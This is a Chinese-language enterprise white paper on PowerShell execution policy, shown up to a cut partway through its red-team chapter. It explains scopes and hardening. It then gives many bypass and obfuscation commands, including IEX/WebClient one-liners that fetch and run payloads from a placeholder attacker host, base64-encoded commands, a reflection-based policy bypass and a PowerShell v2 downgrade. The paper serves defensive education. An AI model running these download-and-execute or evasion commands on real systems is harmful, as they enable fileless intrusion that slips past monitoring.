# 企业级 PowerShell 执行策略, 底层攻防对抗与纵深防御全景白皮书

> **文档性质声明**: 本白皮书面向企业安全团队, 系统管理员, 红队研究员及蓝队架构师撰写, 旨在提供技术认知, 配置指导与防御参考. 所有攻击技术均以教育和防御目的呈现, 严禁用于未经授权的系统.

---

**版本**: v2.0  
**适用平台**: Windows 10/11, Windows Server 2016/2019/2022  
**核心关键词**: PowerShell, ExecutionPolicy, AMSI, CLM, WDAC, AppLocker, JEA, 红队, 蓝队, 纵深防御

---

## 目录

1. [宏观认知: 执行策略的本质, 误区与历史包袱](#一-宏观认知)
2. [机制探秘: 执行策略, 多维作用域与底层优先级体系](#二-机制探秘)
3. [红队视角: 执行策略的经典绕过与混淆艺术](#三-红队视角)
4. [蓝队御敌: 从底层审计到终极纵深防御体系](#四-蓝队御敌)

---

## 一. 宏观认知: 执行策略的本质, 误区与历史包袱

### 1.1 本质定位: "防蚊纱窗" 而非 "防弹玻璃"

在企业安全加固的实践中, 有一个被反复误读的概念 — PowerShell 执行策略 (Execution Policy). 大量初级运维人员乃至部分安全人员, 将其视为系统安全的第一道, 乃至唯一一道防线. 这是一个极其危险的认知偏差.

**最准确的比喻是这样的:**

> **执行策略是一扇"防蚊纱窗", 而不是一块"防弹玻璃".**
>
> 纱窗的作用是: 在房间通风的前提下, 阻止蚊虫偶然飞入. 它能有效防止一个不懂电脑的普通用户不小心双击运行了一个恶意的 `.ps1` 脚本. 但是, 对于任何一个有目的, 有能力的攻击者而言, 推开纱窗, 撕破纱窗, 乃至直接从窗户跳进来, 都是举手之劳.
>
> 防弹玻璃才是真正意义上的安全边界. 它在设计层面就要求对一切外力具备物理抵抗能力, 无论攻击者多么专业, 也无法轻易突破. WDAC (Windows Defender Application Control) 与 CLM (约束语言模式) 的组合, 才更接近这个定义.

**微软官方的权威声明**同样印证了这一点. 微软在官方文档中明确写道:

> "The execution policy is not a security system that restricts user actions. ... A user can easily circumvent a policy by typing the script contents at the command line."
> (执行策略并非限制用户行为的安全系统. 用户可以轻易通过在命令行直接输入脚本内容来绕过策略.)

这意味着, **执行策略 (Execution Policy) 从设计之初就不是一个 "Security Boundary" (安全边界), 而是一个 "Safety Feature" (防呆机制)**. 二者的区别是本质性的:

| 特性 | Safety Feature (防呆机制) | Security Boundary (安全边界) |
|---|---|---|
| **设计目标** | 防止用户意外犯错 | 阻止对手蓄意入侵 |
| **攻击容忍度** | 不考虑蓄意攻击 | 必须对蓄意攻击具备抵抗力 |
| **绕过难度** | 极低 (通常是设计允许的) | 极高 (需要漏洞级利用) |
| **典型案例** | PowerShell 执行策略 | UEFI 安全启动, Windows 内核保护 |
| **微软责任** | 不承诺修复绕过方法 | 一旦绕过即视为严重安全漏洞 |

### 1.2 历史包袱: 微软为何将其设计为"可轻易绕过"

理解这一问题, 需要将时间拨回到 2006 年 PowerShell 1.0 诞生的历史背景.

**核心矛盾是开发者便利性与系统安全性的博弈.**

PowerShell 的设计目标, 是成为一个强大的系统管理自动化平台, 供 IT 管理员编写脚本来管理成千上万台服务器. 如果执行策略被设计为一道无法绕过的坚硬壁垒, 将会产生一系列灾难性的运维后果:

1. **部署中断**: 大量企业使用批量部署工具 (如 SCCM, Ansible) 通过 PowerShell 在目标机器上执行配置脚本. 如果这些脚本因签名问题无法运行, 自动化体系将全面崩溃.
2. **开发者障碍**: 脚本开发者在本地调试脚本时, 如果每次都需要进行代码签名, 将极大降低开发效率. 对于内部工具脚本, 强制签名的成本极高.
3. **紧急响应受阻**: 在应急响应场景下, 安全人员需要在受感染主机上立即执行诊断脚本. 如果无法快速绕过策略, 事故响应时间将大幅延长.

因此, 微软做出了一个**有意识的工程权衡**: 将执行策略设计为一种"摩擦力" (Friction), 而非"城墙" (Wall). 它的目标用户画像是:

- **已防护的对象**: 普通企业员工, 他们可能收到钓鱼邮件, 附件中包含一个 `.ps1` 脚本. 在 `Restricted` 或 `RemoteSigned` 策略下, 双击运行会被阻止, 从而防止了一次意外感染.
- **未防护的对象**: 任何知道 `-ExecutionPolicy Bypass` 参数存在的人. 一旦攻击者获得了命令行执行权限, 执行策略形同虚设.

### 1.3 执行策略的局限性: 为什么无法抵御无文件攻击

**无文件攻击 (Fileless Attack)** 的核心思想, 恰恰是"永远不将恶意代码写入磁盘". 而执行策略的检查逻辑, 是在 PowerShell 引擎**准备从磁盘加载并执行 `.ps1` 文件时**才触发的.

这意味着以下场景完全不受执行策略约束:

1. **直接在命令行输入的代码**: 攻击者将整个恶意逻辑压缩成一行命令, 直接在 `powershell.exe` 的交互会话或 `-Command` 参数中执行. 没有文件, 没有检查.
2. **内存中的字符串执行 (`IEX`, `Invoke-Expression`)**: 攻击者从远程 URL 将脚本内容**下载为字符串**, 存储在内存变量中, 再调用 `Invoke-Expression` 直接在内存中执行. 策略只检查文件, 而字符串不是文件.
3. **反射型 DLL/代码注入**: 攻击者利用 .NET 的反射机制 (Reflection) 将编译好的程序集 (Assembly) 直接加载到当前进程内存, PowerShell 引擎对此没有感知, 执行策略更无从干预.
4. **COM 对象利用**: 通过调用已注册的 COM 对象来间接执行恶意逻辑, 同样绕过脚本文件的执行检查.

> **核心洞见**: 执行策略保护的是"文件系统上的脚本", 而无文件攻击的战场在"内存"中. 两个维度根本不相交, 谈何防护?

---

## 二. 机制探秘: 执行策略, 多维作用域与底层优先级体系

### 2.1 六大执行策略深度对比

PowerShell 提供了六种执行策略, 从最严格到最宽松依次解析如下.

#### 策略一: Restricted (限制)
- **行为**: 禁止所有 PowerShell 脚本文件 (`.ps1`, `.psm1`, `.psd1`) 的执行. 仅允许在交互式会话中逐行输入命令.
- **适用场景**: 不需要脚本能力的普通用户工作站.
- **注意**: Windows 客户端系统的**默认策略**是 `Restricted`, Windows Server 的默认策略是 `RemoteSigned`.

#### 策略二: AllSigned (全部签名)
- **行为**: 所有脚本 (包括本地编写的脚本) 都必须经由受信任的证书颁发机构 (CA) 签名, 才能执行.
- **适用场景**: 对安全性要求极高的生产环境.
- **优势**: 提供了最强的脚本来源验证, 即使攻击者在本地创建了恶意脚本, 也因无法签名而被阻止.
- **局限**: 运维成本最高, 每个脚本都需要签名流程.

#### 策略三: RemoteSigned (远程签名)
- **行为**: 从本地磁盘创建的脚本可以无需签名直接运行. 从网络下载的脚本 (被打上了 Zone.Identifier 标记) 必须经受信任机构签名, 或通过 `Unblock-File` 手动解锁.
- **适用场景**: 服务器和开发者工作站的推荐策略.
- **Windows Server 默认**: 是.

#### 策略四: Unrestricted (不限制)
- **行为**: 所有脚本均可运行. 运行网络下载脚本时会弹出警告提示, 但用户可以选择继续.
- **适用场景**: 测试和开发环境, 不建议在生产环境使用.

#### 策略五: Bypass (绕过)
- **行为**: 完全无任何限制和警告. 所有脚本均可静默运行.
- **适用场景**: 专为脚本内部调用其他 PowerShell 脚本设计 (如构建脚本). **最容易被攻击者利用**.
- **危险等级**: 极高.

#### 策略六: Undefined (未定义)
- **行为**: 当前作用域没有设置任何策略. PowerShell 将沿着优先级链向下查找, 直到找到有效策略. 如果所有作用域均为 `Undefined`, 则回落到系统默认值 (客户端为 `Restricted`).

---

#### 完整策略对比矩阵

| 执行策略 | 本地交互命令 | 本地 .ps1 脚本 | 网络下载脚本 (有 Zone.ID) | UNC 路径/网盘脚本 | 弹出警告 |
|---|---|---|---|---|---|
| **Restricted** | 允许 | **禁止** | **禁止** | **禁止** | 无 (直接拒绝) |
| **AllSigned** | 允许 | 需签名 | 需签名 | 需签名 | 无 (未签名则拒绝) |
| **RemoteSigned** | 允许 | 允许 | 需签名或解锁 | 需签名或解锁 | 无 (未签名则拒绝) |
| **Unrestricted** | 允许 | 允许 | 允许 (弹窗确认) | 允许 (弹窗确认) | 有 |
| **Bypass** | 允许 | 允许 | 允许 (静默) | 允许 (静默) | 无 |
| **Undefined** | (继承上级) | (继承上级) | (继承上级) | (继承上级) | (继承上级) |

---

#### Zone.Identifier 替代数据流 (ADS) 深度解析

当用户通过浏览器, 邮件客户端或 `Invoke-WebRequest` 等方式从互联网下载文件时, Windows 会借助 NTFS 文件系统的**替代数据流 (Alternate Data Stream, ADS)** 功能, 在文件上附加一个名为 `Zone.Identifier` 的元数据流.

```powershell
# 示例: 检查一个下载文件的 Zone.Identifier 信息
# 假设从互联网下载了 test.ps1
Get-Item -Path ".\test.ps1" -Stream *

# 查看 Zone.Identifier 流的具体内容
Get-Content -Path ".\test.ps1" -Stream Zone.Identifier
```

**典型的 Zone.Identifier 内容如下:**

```ini
[ZoneTransfer]
ZoneId=3
ReferrerUrl=https://github.com/some-repo/test.ps1
HostUrl=https://raw.githubusercontent.com/some-repo/test.ps1
```

**ZoneId 对照表:**

| ZoneId | 含义 |
|---|---|
| 0 | 本地计算机 (My Computer) |
| 1 | 本地内网 (Local Intranet) |
| 2 | 受信任站点 (Trusted Sites) |
| 3 | **互联网 (Internet)** — 触发 RemoteSigned 检查 |
| 4 | 受限站点 (Restricted Sites) |

当 `ZoneId=3` 时, 在 `RemoteSigned` 策略下, 该脚本必须拥有有效签名才能运行.

**解除 Zone 标记的正确方式 (`Unblock-File`):**

```powershell
# 使用 Unblock-File 移除 Zone.Identifier 流, 相当于手动"信任"该文件
# 注意: 这本身是一个有意识的信任决策, 不应盲目执行
Unblock-File -Path ".\test.ps1"

# 批量解锁某目录下所有 ps1 文件 (需谨慎!)
Get-ChildItem -Path "C:\Scripts\" -Filter "*.ps1" -Recurse | Unblock-File

# 验证解锁是否成功 (解锁后 Zone.Identifier 流应不再存在)
Get-Item -Path ".\test.ps1" -Stream * | Where-Object { $_.Stream -eq "Zone.Identifier" }
```

---

### 2.2 五大作用域与绝对优先级链路

PowerShell 的执行策略遵循严格的**分层作用域**模型. 不同作用域的策略会相互叠加, 高优先级的作用域设置会覆盖低优先级的设置.

#### 优先级链路图 (由高到低)

```
[最高优先级]
      |
      v
MachinePolicy  (组策略 - 机器级, HKLM\Software\Policies\Microsoft\Windows\PowerShell)
      |
      v
UserPolicy     (组策略 - 用户级, HKCU\Software\Policies\Microsoft\Windows\PowerShell)
      |
      v
Process        (当前进程环境变量, $env:PSExecutionPolicyPreference 或 -ExecutionPolicy 参数)
      |
      v
CurrentUser    (当前用户注册表, HKCU\SOFTWARE\Microsoft\PowerShell\1\ShellIds\...)
      |
      v
LocalMachine   (本机注册表, HKLM\SOFTWARE\Microsoft\PowerShell\1\ShellIds\...)
      |
      v
[最低优先级 / 系统默认]
```

#### 五大作用域详细对比

| 作用域 | 存储位置 | 修改权限 | 持久性 | 典型用途 |
|---|---|---|---|---|
| **MachinePolicy** | `HKLM\Software\Policies\...` (GPO) | 仅域管理员/本地管理员 (GPO) | 永久 (直到策略更改) | 企业统一管控, 普通用户无法修改 |
| **UserPolicy** | `HKCU\Software\Policies\...` (GPO) | 仅管理员 (GPO) | 永久 (直到策略更改) | 针对特定用户的 GPO 策略 |
| **Process** | 进程内存 (`$env:PSExecutionPolicyPreference`) | **任何用户** (仅影响当前进程) | 进程生命周期内 | 临时绕过, 最常被攻击者利用 |
| **CurrentUser** | `HKCU\SOFTWARE\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell` | **当前用户** (无需管理员权限) | 永久写入注册表 | 用户个人偏好设置 |
| **LocalMachine** | `HKLM\SOFTWARE\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell` | 需要本地管理员权限 | 永久写入注册表 | 机器级默认策略 |

**关键安全洞察:**

> **Process 作用域是最大的安全隐患.** 它不需要任何特权, 任何用户都可以通过在启动 PowerShell 时附加 `-ExecutionPolicy Bypass` 参数来设置当前进程的策略为 `Bypass`. 这也是为什么仅仅设置 `LocalMachine` 策略不够安全的根本原因.

> **只有 MachinePolicy 和 UserPolicy (通过 GPO 下发) 才是真正不可被普通用户绕过的.** 但即便如此, 攻击者仍然可以通过其他方式 (如不使用 `.ps1` 文件, 改用命令行) 来规避脚本执行检查.

```powershell
# 查看所有作用域的当前策略状态 (运维必会命令)
Get-ExecutionPolicy -List

# 输出示例:
#         Scope ExecutionPolicy
#         ----- ---------------
# MachinePolicy       Undefined
#    UserPolicy       Undefined
#       Process       Undefined
#   CurrentUser       Undefined
#  LocalMachine    RemoteSigned

# 查看当前生效策略 (即优先级最高的非 Undefined 策略)
Get-ExecutionPolicy

# 通过 GPO 设置 MachinePolicy (需要在组策略管理中配置, 以下是手动模拟, 生产环境应使用 GPO)
# 注册表路径: HKLM\Software\Policies\Microsoft\Windows\PowerShell
# 键名: ExecutionPolicy, 类型: REG_SZ, 值: RemoteSigned
Set-ItemProperty -Path "HKLM:\Software\Policies\Microsoft\Windows\PowerShell" `
    -Name "ExecutionPolicy" -Value "RemoteSigned" -Type String
```

---

### 2.3 架构陷阱: 32 位与 64 位的"分身"策略隔离

这是企业环境中一个极易被忽视且极具实战价值的安全盲区.

#### 核心问题描述

在 64 位 Windows 系统上, 存在**两套相互独立**的 PowerShell 环境:

| 架构 | 可执行文件路径 | 注册表存储路径 |
|---|---|---|
| **64 位 PowerShell** | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `HKLM\SOFTWARE\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell` |
| **32 位 PowerShell** | `C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` | `HKLM\SOFTWARE\Wow6432Node\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell` |

> **反直觉的文件夹命名**: `SysWOW64` 存放的是 **32 位**程序, `System32` 存放的是 **64 位**程序. 这是历史遗留原因造成的命名混乱.

#### 安全漏洞场景

假设企业管理员只针对 64 位 PowerShell 配置了严格的 `AllSigned` 策略:

```powershell
# 管理员在 64 位 PowerShell 中设置了 AllSigned 策略 (仅影响 64 位注册表路径)
Set-ExecutionPolicy AllSigned -Scope LocalMachine

# 验证 64 位策略 (结果为 AllSigned)
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Command "Get-ExecutionPolicy"
# 输出: AllSigned

# 攻击者直接调用 32 位 PowerShell (读取的是 Wow6432Node 路径, 策略为 Undefined/Restricted)
C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe -Command "Get-ExecutionPolicy"
# 输出: Restricted (默认值, 且没有 AllSigned 的签名限制)

# 攻击者通过 32 位 powershell 直接绕过
C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe `
    -ExecutionPolicy Bypass -File "malicious.ps1"
```

#### 正确的修复方法

管理员必须**同时**为两个架构的 PowerShell 配置执行策略:

```powershell
# 方法一: 分别在两个架构的 PowerShell 中执行 Set-ExecutionPolicy (推荐使用 GPO 替代)

# 在 64 位 PowerShell 中设置
Set-ExecutionPolicy AllSigned -Scope LocalMachine -Force

# 在 32 位 PowerShell 中设置 (通过注册表直接写入 Wow6432Node)
$wow6432Path = "HKLM:\SOFTWARE\Wow6432Node\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell"
if (-not (Test-Path $wow6432Path)) {
    New-Item -Path $wow6432Path -Force
}
Set-ItemProperty -Path $wow6432Path -Name "ExecutionPolicy" -Value "AllSigned" -Type String

# 验证 32 位策略
$result = C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe `
    -Command "Get-ExecutionPolicy -Scope LocalMachine"
Write-Host "32-bit PowerShell LocalMachine Policy: $result"
```

> **更彻底的解决方案**: 通过 GPO 下发策略时, 需要在组策略管理编辑器中**同时**配置 `Computer Configuration > Administrative Templates > Windows Components > Windows PowerShell` 下的策略. GPO 在推送时会同时写入 `HKLM\Software\Policies` 和 `HKLM\Software\Wow6432Node\Policies` 两个路径, 从而同时覆盖两个架构.

---

## 三. 红队视角: 执行策略的经典绕过与混淆艺术

> **免责声明**: 本章节内容仅供安全研究人员了解攻击面, 指导防御策略制定. 所有技术均在授权测试环境中使用. 了解攻击者的手法, 是构建有效防御的前提.

### 3.1 进程参数级绕过 (`-ExecutionPolicy Bypass`)

#### 底层原理

这是最直接, 最常见的绕过方式. 通过向 `powershell.exe` 进程传入 `-ExecutionPolicy Bypass` 参数, 攻击者在**当前进程的 Process 作用域**中将策略设置为 `Bypass`. 由于 Process 作用域的优先级高于 LocalMachine 和 CurrentUser, 本地配置的任何限制均被覆盖.

PowerShell 进程参数解析器允许参数名的**缩写形式**, 只要缩写不产生歧义即可. 这也为混淆提供了空间.

```powershell
# 标准形式
powershell.exe -ExecutionPolicy Bypass -File .\script.ps1

# 等效缩写形式 1 (最常见的 Bypass 变体)
powershell.exe -EP Bypass -File .\script.ps1

# 等效缩写形式 2
powershell.exe -Ex Bypass -File .\script.ps1

# 等效缩写形式 3 (更短的缩写, 只要不与其他参数冲突)
powershell.exe -E Bypass -File .\script.ps1

# 组合混淆: 大小写混合 (PowerShell 参数名不区分大小写)
powershell.exe -eXeCUTiOnpOLiCy bYpAsS -noprofile -windowstyle hidden -File .\stage1.ps1

# 进一步组合: 隐藏窗口 + 无配置文件 + Bypass (典型的恶意软件启动特征)
powershell.exe -w hidden -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')"
```

#### 攻击者的混淆进化

```powershell
# 利用环境变量来拼接 powershell 路径, 对抗基于文件路径的检测
%SystemRoot%\system32\WindowsPowerShell\v1.0\powershell.exe -EP Bypass

# 利用 cmd 的字符串分割 (^) 对抗简单的字符串匹配签名
power^shell.^exe -^E^xecu^tionPo^licy B^ypass

# 通过 cmd 的 set 命令拼接字符串
cmd /c "set a=pow&set b=ersh&set c=ell&call %a%%b%%c% -ep bypass -file .\s.ps1"
```

---

### 3.2 管道与标准输入流绕过

#### 底层原理

当 PowerShell 通过**标准输入流 (stdin)** 接收脚本内容时, 它并不是在读取一个 `.ps1` 文件, 而是在处理来自管道的字符串流. 执行策略的检查针对的是文件执行, 而非管道输入的命令处理. 因此, 通过管道传入的脚本内容不受执行策略限制.

```powershell
# 方法 1: 通过 Get-Content 读取脚本内容并通过管道传入 powershell stdin
Get-Content .\malicious.ps1 | powershell -

# 方法 2: 通过 type 命令 (cmd 内置) 实现相同效果
type .\malicious.ps1 | powershell -

# 方法 3: 通过 cat 别名 (Get-Content 的别名)
cat .\malicious.ps1 | powershell.exe -noprofile -

# 方法 4: 从远程 URL 下载内容并通过管道执行
# 注意: curl.exe 是 Windows 10 内置的命令, 输出到 stdout
curl.exe -s http://attacker.com/payload.ps1 | powershell -

# 方法 5: 在 PowerShell 内部使用 Write-Output 将字符串传入新的 PowerShell 实例
Write-Output "Write-Host 'Execution Policy Bypassed via Pipeline'" | powershell -
```

---

### 3.3 编码命令绕过 (`-EncodedCommand`)

#### 底层原理

PowerShell 的 `-EncodedCommand` (或 `-Enc`) 参数接受一个 **UTF-16LE (Little-Endian) Base64 编码的字符串**, 将其解码后作为命令执行. 这一合法功能被攻击者大量利用, 因为它天然地对命令内容进行了混淆, 可以绕过很多基于关键词匹配的简单检测规则.

```powershell
# 步骤一: 准备原始恶意命令
$originalCommand = 'IEX (New-Object Net.WebClient).DownloadString("http://attacker.com/p.ps1")'

# 步骤二: 将命令转换为 UTF-16LE 字节数组, 再进行 Base64 编码
# 注意: 必须是 UTF-16LE 编码, 不是 UTF-8, 这是 PowerShell 的要求
$encodedBytes = [System.Text.Encoding]::Unicode.GetBytes($originalCommand)
$encodedCommand = [Convert]::ToBase64String($encodedBytes)

Write-Host "Encoded Command: $encodedCommand"
# 示例输出 (实际值会有所不同):
# SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8AYQB0AHQAYQBjAGsAZQByAC4AYwBvAG0ALwBwAC4AcABzADEAIgApAA==

# 步骤三: 使用 -EncodedCommand 执行 (参数名同样支持缩写混淆)
powershell.exe -EncodedCommand $encodedCommand
powershell.exe -Enc $encodedCommand       # 等效缩写
powershell.exe -en $encodedCommand        # 更短缩写
powershell.exe -encodedco $encodedCommand # 部分缩写

# 进阶混淆: 在 Base64 字符串中插入空格或换行 (PowerShell 会忽略)
# 然后再对整个命令进行二次编码, 形成多层编码混淆
$layerTwo = [Convert]::ToBase64String(
    [System.Text.Encoding]::Unicode.GetBytes(
        "powershell -enc $encodedCommand"
    )
)
# 最终: powershell -enc <double_encoded_string>

# 防御方: 如何解码嫌疑 Base64 命令 (蓝队分析工具)
function Decode-PS1EncodedCommand {
    param([string]$EncodedString)
    # 处理 Base64 字符串可能包含的空格
    $CleanBase64 = $EncodedString -replace '\s', ''
    try {
        $DecodedBytes = [Convert]::FromBase64String($CleanBase64)
        $DecodedString = [System.Text.Encoding]::Unicode.GetString($DecodedBytes)
        return $DecodedString
    } catch {
        Write-Warning "解码失败, 可能不是有效的 UTF-16LE Base64 编码: $_"
    }
}

# 使用示例
Decode-PS1EncodedCommand -EncodedString $encodedCommand
```

---

### 3.4 内存注入与远程下载执行 (`IEX` + `WebClient`)

#### 底层原理

这是**无文件攻击**的核心技术之一. `Invoke-Expression` (别名 `IEX`) 将一个字符串作为 PowerShell 代码立即执行. `Net.WebClient.DownloadString()` 从远程 URL 获取内容作为字符串返回. 两者组合, 实现了"从互联网下载代码并直接在内存中执行", 全程没有任何文件落地.

```powershell
# 经典一句话无文件攻击 (最基础形式, 现代 AMSI 已可检测此特征)
IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')

# 变体 1: 使用 Invoke-Expression 全名
Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://c2.attacker.com/s.ps1')

# 变体 2: 使用 Invoke-RestMethod (更现代的 HTTP 客户端)
IEX (Invoke-RestMethod -Uri 'https://attacker.com/payload.ps1')

# 变体 3: 通过变量中转, 对抗关键词检测
$url = 'http' + '://' + 'attacker.com/payload.ps1' # 字符串拼接混淆 URL
$wc = New-Object Net.WebClient
$code = $wc.DownloadString($url)
IEX $code

# 变体 4: 利用 [Net.ServicePointManager] 忽略 TLS 证书错误
[Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
IEX (New-Object Net.WebClient).DownloadString('https://attacker.com/payload.ps1')

# 变体 5: 先下载为字节数组, 再解码为字符串, 再执行
$bytes = (New-Object Net.WebClient).DownloadData('http://attacker.com/encoded_payload.txt')
$decoded = [System.Text.Encoding]::UTF8.GetString($bytes)
IEX $decoded

# 变体 6: 通过 [scriptblock]::Create() 动态创建脚本块执行
$code = (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')
& ([scriptblock]::Create($code))

# 高级混淆变体: 利用 Get-Item / Get-ChildItem 别名, 以及反转字符串
# 将 "IEX" 反转为 "XEI", 存入变量, 再通过 Invoke-Expression 调用, 绕过简单的 IEX 检测
$iex_alias = 'IEX'[-1..-3] -join '' # 结果: "XEI" 的反转... 实际要反转才是 IEX
# 正确的反转方式:
$reversed = 'XEI'  # "IEX" 逐字符反转
$iex_func = $reversed[-1..-($reversed.Length)] -join '' # 还原为 "IEX"
# 更简洁的方式:
& (Get-Command -Name ('IEX'[2,1,0] -join '')) "Write-Host 'Test'"
```

---

### 3.5 使用 PowerShell V2 旧版本运行

#### 底层原理

PowerShell V2 于 Windows 7 时代引入, 至今仍作为可选组件在 Windows 10/11 上默认保留. **PowerShell V2 完全没有 AMSI 接口, 没有脚本块日志记录 (Script Block Logging), 没有模块日志记录 (Module Logging)**. 对攻击者而言, 这相当于乘坐时光机回到了"远古的无监控时代".

```powershell
# 检查系统是否安装了 PowerShell V2
Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root

# 检查 .NET 2.0 运行时 (PS V2 依赖)
Get-WindowsOptionalFeature -Online -FeatureName NetFx3

# 攻击者启动 PowerShell V2 (绕过所有现代安全机制)
powershell.exe -version 2 -Command "Write-Host 'Running in PowerShell V2, no AMSI, no Script Block Logging!'"

# 在 PS V2 中执行无文件攻击 (AMSI 形同虚设)
powershell.exe -version 2 -ExecutionPolicy bypass -Command `
    "IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')"

# 验证当前 PS 版本
$PSVersionTable.PSVersion
```

**蓝队应对措施**: 在不需要兼容性的环境中, 强烈建议**彻底移除 PowerShell V2**:

```powershell
# 检测哪些机器仍然启用了 PS V2 (审计命令)
Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root |
    Select-Object FeatureName, State

# 禁用 PowerShell V2 (需要管理员权限, 建议通过 GPO 批量执行)
Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root -NoRestart
Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2 -NoRestart

# 验证禁用结果
Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root
```

---

### 3.6 通过 `Invoke-Command` 远程执行绕过本地策略

#### 底层原理

`Invoke-Command` 利用 WS-Management (WinRM) 协议, 在**远程计算机**上创建一个新的 PowerShell 会话并执行代码. 远程执行的代码受**远程计算机**的执行策略约束, 而不是攻击者本地机器的策略. 如果攻击者已经控制了一台远程机器 (如配置宽松的跳板机), 可以借此绕过本地限制.

```powershell
# 场景: 本地机器策略为 AllSigned, 但目标机器策略为 Bypass 或 Unrestricted
# 攻击者通过 Invoke-Command 将恶意代码在目标机器上执行

# 方式 1: 直接远程执行脚本块
$creds = Get-Credential  # 或使用已有的凭证对象
Invoke-Command -ComputerName TARGET-HOST -Credential $creds -ScriptBlock {
    # 此代码在目标机器上执行, 受目标机器策略约束
    IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')
}

# 方式 2: 将本地脚本文件发送到远程机器执行 (绕过本地文件签名检查)
Invoke-Command -ComputerName TARGET-HOST -Credential $creds -FilePath ".\local_unsigned.ps1"
# 注意: -FilePath 参数会将本地文件内容发送到远程执行,
# 在本地不进行签名检查, 目标机器的策略才是关键

# 方式 3: 通过 PSSession 建立持久连接
$session = New-PSSession -ComputerName TARGET-HOST -Credential $creds
Invoke-Command -Session $session -ScriptBlock { Get-Process }

# 方式 4: 在已建立的会话中逐步执行复杂操作
Enter-PSSession -Session $session
# 此时攻击者处于目标机器的 PowerShell 会话中, 完全绕过本地策略
```

---

### 3.7 内存直接修改: 动态篡改当前会话上下文

#### 底层原理

这是一种**通过反射 (Reflection) 直接修改 .NET CLR 内存状态**来绕过约束的高级技术. PowerShell 的执行策略状态存储在 `System.Management.Automation` 程序集的内部变量中. 攻击者可以利用 .NET 反射机制直接访问并修改这个内部变量, 实现在当前运行会话中实时切换策略, 甚至强制解除 CLM 约束.

```powershell
# 技术一: 修改当前会话的执行策略内部状态 (无需参数, 无需新建进程)
# 原理: 通过反射访问 PowerShell 引擎内部的 AuthorizationManager 并替换为 null
function Bypass-ExecutionPolicyViaReflection {
    # 获取当前 PowerShell 会话的 ExecutionContext 对象
    $context = $ExecutionContext.GetType().GetField(
        '_context',
        [System.Reflection.BindingFlags]'NonPublic,Instance'
    ).GetValue($ExecutionContext)

    # 通过反射获取 AuthorizationManager 字段 (这个字段控制执行策略检查)
    $authMgr = $context.GetType().GetField(
        '_authorizationManager',
        [System.Reflection.BindingFlags]'NonPublic,Instance'
    )

    # 将 AuthorizationManager 设置为 null, 绕过所有授权检查
    $authMgr.SetValue($context, $(New-Object System.Management.Automation.AuthorizationManager 'Microsoft.PowerShell'))

    Write-Host "AuthorizationManager 已通过反射被替换, 执行策略在当前会话中失效"
}

# 技术二: 强制修改 $env:PSExecutionPolicyPreference 环境变量 (更简单的变体)
# 这等效于在 Process 作用域设置 Bypass
$env:PSExecutionPolicyPreference = "Bypass"
# 验证
Get-ExecutionPolicy  # 输出: Bypass

# 技术三: 利用 COM 对象的 Shell.Application 间接执行 (不经过 PS 引擎检查)
$shell = New-Object -ComObject Shell.Application
$shell.ShellExecute(
    "powershell.exe",
    "-nop -exec bypass -w hidden -c `"IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/p.ps1')`"",
    "",
    "open",
    1
)
```

---

### 3.8 别名与快捷方式混淆绕过

#### 底层原理

PowerShell 内置了大量命令别名 (Alias), 这些别名在功能上完全等同于原始命令, 但对基于字符串关键词匹配的安全检测构成挑战. 攻击者通过组合使用别名, 字符串拼接, 字符替换等混淆手段, 制造与已知恶意命令特征迥异的变体.

```powershell
# 查看所有内置别名 (攻击者的"词汇表")
Get-Alias | Sort-Object Name

# 关键别名对照表:
# iex  ->  Invoke-Expression  (最危险的别名, 可直接执行字符串代码)
# sal  ->  Set-Alias          (可用于动态创建新别名)
# iwr  ->  Invoke-WebRequest  (用于下载内容)
# curl ->  Invoke-WebRequest  (curl 在 PS 中也是 IWR 的别名, 注意与 curl.exe 区分)
# gc   ->  Get-Content
# %    ->  ForEach-Object
# ?    ->  Where-Object

# 技术一: 通过 sal 动态创建自定义混淆别名
sal xor Invoke-Expression  # 将 xor 设置为 IEX 的别名
xor "Write-Host 'Bypassed via custom alias'"  # 等效于 IEX "..."

# 技术二: 字符串拼接构造命令名, 再通过 & 调用运算符执行
$cmd = 'Invoke' + '-' + 'Expression'  # 拼接出 "Invoke-Expression"
& $cmd "Write-Host 'Bypassed via string concatenation'"

# 技术三: 字符数组重组 (更复杂的混淆)
# 将 "IEX" 字符串以字符数组形式存储, 最后再 -join 还原
$obfuscated = [char[]]@(73, 69, 88)  # 73=I, 69=E, 88=X 的 ASCII 码
$iex_name = $obfuscated -join ''       # 还原为 "IEX"
& $iex_name "Write-Host 'Bypassed via char array'"

# 技术四: 利用 [char] 类型转换混淆关键字符
# 将敏感命令转换为 ASCII 码序列, 运行时再还原
$hidden_cmd = ([char]73) + ([char]69) + ([char]88)  # "IEX"
& $hidden_cmd ('W' + 'rite' + '-' + 'Host "test"')  # 输出: test

